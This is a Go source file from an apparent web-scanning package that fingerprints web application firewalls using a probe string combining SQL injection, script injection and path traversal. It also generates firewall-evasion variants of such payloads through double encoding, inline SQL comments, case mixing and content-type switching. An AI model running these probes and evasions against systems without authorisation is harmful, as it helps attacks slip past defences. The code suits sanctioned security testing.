package webprobe

import (
	"context"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"strings"
	"time"
)

// WAFDetectOptions configures active WAF/CDN fingerprinting against an endpoint.
type WAFDetectOptions struct {
	TargetHost  string                                                            `json:"target_host"`
	TargetPort  int                                                               `json:"target_port"`
	UseTLS      bool                                                              `json:"use_tls"`
	StrictTLS   bool                                                              `json:"strict_tls,omitempty"`
	CACertPEM   string                                                            `json:"ca_cert_pem,omitempty"`
	EnableHTTP2 *bool                                                             `json:"enable_http2,omitempty"`
	TimeoutSec  int                                                               `json:"timeout_seconds,omitempty"`
	Path        string                                                            `json:"path,omitempty"`
	Profiles    []AuthProfile                                                     `json:"profiles,omitempty"`
	ProfileName string                                                            `json:"profile_name,omitempty"`
	DialContext func(ctx context.Context, network, addr string) (net.Conn, error) `json:"-"`
}

// WAFFingerprintReport captures active WAF/CDN detection and recommended tamper techniques.
type WAFFingerprintReport struct {
	GeneratedAt        string   `json:"generated_at"`
	TargetHost         string   `json:"target_host"`
	TargetPort         int      `json:"target_port"`
	Detected           bool     `json:"detected"`
	Vendor             string   `json:"vendor"`
	Confidence         float64  `json:"confidence"`
	BaselineStatus     int      `json:"baseline_status"`
	ProvokedStatus     int      `json:"provoked_status"`
	Signals            []string `json:"signals"`
	RecommendedTampers []string `json:"recommended_tampers"`
	DurationMs         int64    `json:"duration_ms"`
}

// TamperedVariant pairs a mutation style with an encoded payload and optional Content-Type override.
type TamperedVariant struct {
	Technique   string
	Payload     string
	ContentType string
}

// DetectWAFActive compares a benign request against a provocative SQLi/XSS/LFI probe
// to fingerprint Cloudflare, AWS WAF, ModSecurity, Akamai, Imperva, or F5 BIG-IP ASM.
func DetectWAFActive(ctx context.Context, opts WAFDetectOptions) (*WAFFingerprintReport, error) {
	start := time.Now()
	normHost, err := ValidateAndNormalizeTargetHost(opts.TargetHost)
	if err != nil {
		return nil, err
	}
	port := opts.TargetPort
	if port <= 0 {
		if opts.UseTLS {
			port = 443
		} else {
			port = 80
		}
	}
	if port < 1 || port > 65535 {
		return nil, fmt.Errorf("target_port must be between 1 and 65535")
	}
	if port == 5432 {
		return nil, fmt.Errorf("SCOPE_VIOLATION: port 5432 is prohibited")
	}
	basePath := strings.TrimSpace(opts.Path)
	if basePath == "" {
		basePath = "/"
	}
	if !strings.HasPrefix(basePath, "/") || HasHTTPControlOrSpace(basePath) {
		return nil, fmt.Errorf("invalid path %q", opts.Path)
	}

	var mgr *AuthProfileManager
	if len(opts.Profiles) > 0 {
		mgr, err = NewAuthProfileManager(opts.Profiles)
		if err != nil {
			return nil, err
		}
		defer mgr.Zeroize()
	}

	timeout := opts.TimeoutSec
	if timeout <= 0 || timeout > 60 {
		timeout = 10
	}
	enableHTTP2 := true
	if opts.EnableHTTP2 != nil {
		enableHTTP2 = *opts.EnableHTTP2
	}
	client, err := NewWebProbeHTTPClientWithTLS(
		time.Duration(timeout)*time.Second,
		enableHTTP2,
		opts.DialContext,
		&TLSClientOptions{ServerName: normHost, StrictTLS: opts.StrictTLS, CACertPEM: opts.CACertPEM},
	)
	if err != nil {
		return nil, err
	}

	scheme := "http"
	if opts.UseTLS {
		scheme = "https"
	}
	baseURL := fmt.Sprintf("%s://%s", scheme, net.JoinHostPort(normHost, fmt.Sprintf("%d", port)))

	doGet := func(reqPath string) (int, http.Header, string, error) {
		req, rErr := http.NewRequestWithContext(ctx, http.MethodGet, baseURL+reqPath, nil)
		if rErr != nil {
			return 0, nil, "", rErr
		}
		req.Header.Set("User-Agent", "Ric0-WAFProbe/1.0")
		if mgr != nil && opts.ProfileName != "" {
			_ = mgr.ApplyToRequest(ctx, opts.ProfileName, req, client, baseURL)
		}
		resp, dErr := client.Do(req)
		if dErr != nil {
			return 0, nil, "", dErr
		}
		b, _ := io.ReadAll(io.LimitReader(resp.Body, 64*1024))
		_ = resp.Body.Close()
		return resp.StatusCode, resp.Header.Clone(), string(b), nil
	}

	baseStatus, baseHdr, baseBody, bErr := doGet(basePath)
	if bErr != nil {
		return nil, bErr
	}
	sep := "?"
	if strings.Contains(basePath, "?") {
		sep = "&"
	}
	provokePath := basePath + sep + "rico_waf_chk=%27%20OR%201=1--%3Cscript%3Ealert(1)%3C/script%3E&f=../../etc/passwd"
	provStatus, provHdr, provBody, pErr := doGet(provokePath)
	if pErr != nil {
		return nil, pErr
	}

	vendor, conf, signals := classifyWAFSignals(baseStatus, provStatus, baseHdr, provHdr, baseBody, provBody)
	detected := vendor != "" || (baseStatus < 400 && (provStatus == http.StatusForbidden || provStatus == http.StatusNotAcceptable || provStatus == http.StatusMethodNotAllowed))
	if detected && vendor == "" {
		vendor = "Generic Blocking WAF"
		conf = 0.72
	}

	tampers := defaultTampersForVendor(vendor)
	return &WAFFingerprintReport{
		GeneratedAt:        time.Now().UTC().Format(time.RFC3339),
		TargetHost:         normHost,
		TargetPort:         port,
		Detected:           detected,
		Vendor:             vendor,
		Confidence:         conf,
		BaselineStatus:     baseStatus,
		ProvokedStatus:     provStatus,
		Signals:            signals,
		RecommendedTampers: tampers,
		DurationMs:         time.Since(start).Milliseconds(),
	}, nil
}

func classifyWAFSignals(baseStatus, provStatus int, baseHdr, provHdr http.Header, _, provBody string) (string, float64, []string) {
	allHdr := strings.ToLower(flattenHeaderString(baseHdr) + "\n" + flattenHeaderString(provHdr))
	lowBody := strings.ToLower(provBody)
	var signals []string

	if baseStatus != provStatus && (provStatus == 403 || provStatus == 406) {
		signals = append(signals, fmt.Sprintf("status_transition:%d->%d", baseStatus, provStatus))
	}

	type wafSig struct {
		name    string
		hdrKeys []string
		bKeys   []string
		conf    float64
	}
	sigs := []wafSig{
		{"Cloudflare WAF", []string{"cf-ray", "server: cloudflare", "__cfduid", "cf-mitigated"}, []string{"attention required! | cloudflare", "cloudflare ray id"}, 0.96},
		{"AWS WAF", []string{"x-amzn-errortype", "x-amz-cf-id", "awselb", "x-amzn-waf-"}, []string{"request blocked", "aws waf"}, 0.92},
		{"ModSecurity / OWASP CRS", []string{"mod_security", "nyob", "x-mod-sec"}, []string{"mod_security", "not acceptable!", "this error was generated by mod_security"}, 0.94},
		{"Akamai Kona / Edge WAF", []string{"akamai", "x-akamai-", "ak_bmsc"}, []string{"reference #", "access denied - akamai"}, 0.91},
		{"Imperva Incapsula", []string{"x-iinfo", "visid_incap", "incap_ses", "x-cdn: imperva"}, []string{"incapsula incident id", "_incapsula_resource"}, 0.95},
		{"F5 BIG-IP ASM", []string{"bigipserver", "x-wa-info", "ts01"}, []string{"the requested url was rejected", "support id:"}, 0.93},
		{"Sucuri CloudProxy", []string{"x-sucuri-id", "server: sucuri"}, []string{"access denied - sucuri website firewall"}, 0.95},
	}

	for _, s := range sigs {
		matched := false
		for _, hk := range s.hdrKeys {
			if strings.Contains(allHdr, hk) {
				signals = append(signals, "hdr:"+hk)
				matched = true
			}
		}
		for _, bk := range s.bKeys {
			if strings.Contains(lowBody, bk) {
				signals = append(signals, "body:"+bk)
				matched = true
			}
		}
		if matched {
			return s.name, s.conf, signals
		}
	}
	if len(signals) > 0 {
		return "", 0.70, signals
	}
	return "", 0.0, nil
}

func defaultTampersForVendor(vendor string) []string {
	v := strings.ToLower(vendor)
	switch {
	case strings.Contains(v, "cloudflare"), strings.Contains(v, "aws"):
		return []string{"unicode_json", "double_url", "sql_inline_comment", "content_type_switch"}
	case strings.Contains(v, "modsecurity"):
		return []string{"sql_inline_comment", "double_url", "case_ws_mix", "hpp_duplicate"}
	default:
		return []string{"double_url", "unicode_json", "sql_inline_comment", "case_ws_mix", "content_type_switch"}
	}
}

// IsWAFBlockStatus reports whether an HTTP response looks like a WAF/IPS rejection.
func IsWAFBlockStatus(status int, body string) bool {
	if status == http.StatusForbidden || status == http.StatusNotAcceptable {
		return true
	}
	low := strings.ToLower(body)
	return strings.Contains(low, "cloudflare ray id") ||
		strings.Contains(low, "incapsula incident id") ||
		strings.Contains(low, "the requested url was rejected") ||
		strings.Contains(low, "generated by mod_security")
}

// GenerateTamperPayloads produces adaptive WAF evasion variants for SQLi, XSS, LFI, and SSTI payloads.
func GenerateTamperPayloads(payload, vector string, styles ...string) []TamperedVariant {
	if len(styles) == 0 {
		styles = []string{"double_url", "unicode_json", "sql_inline_comment", "case_ws_mix", "content_type_switch"}
	}
	var out []TamperedVariant
	seen := make(map[string]bool)
	add := func(tech, p, ct string) {
		k := tech + "|" + p + "|" + ct
		if !seen[k] && p != "" {
			seen[k] = true
			out = append(out, TamperedVariant{Technique: tech, Payload: p, ContentType: ct})
		}
	}

	lowVec := strings.ToLower(vector)
	for _, st := range styles {
		switch st {
		case "double_url":
			enc := url.QueryEscape(url.QueryEscape(payload))
			add("double_url", enc, "")
		case "unicode_json":
			add("unicode_json", toJSONUnicodeEscapes(payload), "application/json")
		case "sql_inline_comment":
			if strings.Contains(lowVec, "sql") {
				p := strings.ReplaceAll(payload, "UNION SELECT", "/*!50000UnIoN*//*!50000SeLeCt*/")
				p = strings.ReplaceAll(p, "AND", "/*!50000AnD*/")
				p = strings.ReplaceAll(p, "OR", "/*!50000Or*/")
				p = strings.ReplaceAll(p, " ", "/**/")
				add("sql_inline_comment", p, "")
			} else if strings.Contains(lowVec, "lfi") || strings.Contains(lowVec, "path") {
				add("double_dot_slash_evasion", strings.ReplaceAll(payload, "../", "....//"), "")
			}
		case "case_ws_mix":
			p := strings.ReplaceAll(payload, "<script>", "<ScRiPt/x>")
			p = strings.ReplaceAll(p, "<svg", "<sVg%09")
			p = strings.ReplaceAll(p, "SELECT", "sElEcT")
			p = strings.ReplaceAll(p, "UNION", "uNiOn")
			p = strings.ReplaceAll(p, " ", "\t")
			add("case_ws_mix", p, "")
		case "content_type_switch":
			add("content_type_switch_text_plain", payload, "text/plain")
		}
	}
	return out
}

func toJSONUnicodeEscapes(in string) string {
	var b strings.Builder
	for _, r := range in {
		switch r {
		case '<', '>', '\'', '"', '/', '=', '(':
			fmt.Fprintf(&b, "\\u%04x", r)
		default:
			b.WriteRune(r)
		}
	}
	return b.String()
}
